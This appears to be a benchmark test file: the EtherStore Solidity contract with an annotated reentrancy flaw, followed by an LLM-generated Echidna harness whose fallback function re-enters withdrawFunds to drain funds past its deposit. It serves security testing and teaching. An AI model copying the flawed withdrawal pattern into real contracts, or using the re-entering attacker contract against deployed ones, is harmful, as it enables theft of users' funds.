/*
 * @source: https://github.com/sigp/solidity-security-blog
 * @author: Suhabe Bugrara
 * @vulnerable_at_lines: 27
 */

//added pragma version
pragma solidity ^0.4.0;

contract EtherStore {

    uint256 public withdrawalLimit = 1 ether;
    mapping(address => uint256) public lastWithdrawTime;
    mapping(address => uint256) public balances;

    function depositFunds() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdrawFunds (uint256 _weiToWithdraw) public {
        require(balances[msg.sender] >= _weiToWithdraw);
        // limit the withdrawal
        require(_weiToWithdraw <= withdrawalLimit);
        // limit the time allowed to withdraw
        require(now >= lastWithdrawTime[msg.sender] + 1 weeks);
        // <yes> <report> REENTRANCY
        require(msg.sender.call.value(_weiToWithdraw)());
        balances[msg.sender] -= _weiToWithdraw;
        lastWithdrawTime[msg.sender] = now;
    }
 }

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
pragma solidity ^0.4.0;

contract Victim {
    function Victim(EtherStore s) public payable { s.depositFunds.value(msg.value)(); }
    function () public payable {}
}

contract EchidnaHarness {
    EtherStore public store;
    uint256 public deposited;
    uint256 public withdrawn;

    function EchidnaHarness() public payable {
        store = new EtherStore();
        Victim v = (new Victim).value(4 ether)(store);  // victim deposits 4 ETH
        store.depositFunds.value(1 ether)();            // attacker deposits 1 ETH
        deposited = 1 ether;
    }

    function attack() public {
        store.withdrawFunds(1 ether);
        // an honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited);   // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(store).balance >= 1 ether) {
            store.withdrawFunds(1 ether); // re-enter before balance is decremented
        }
    }
}
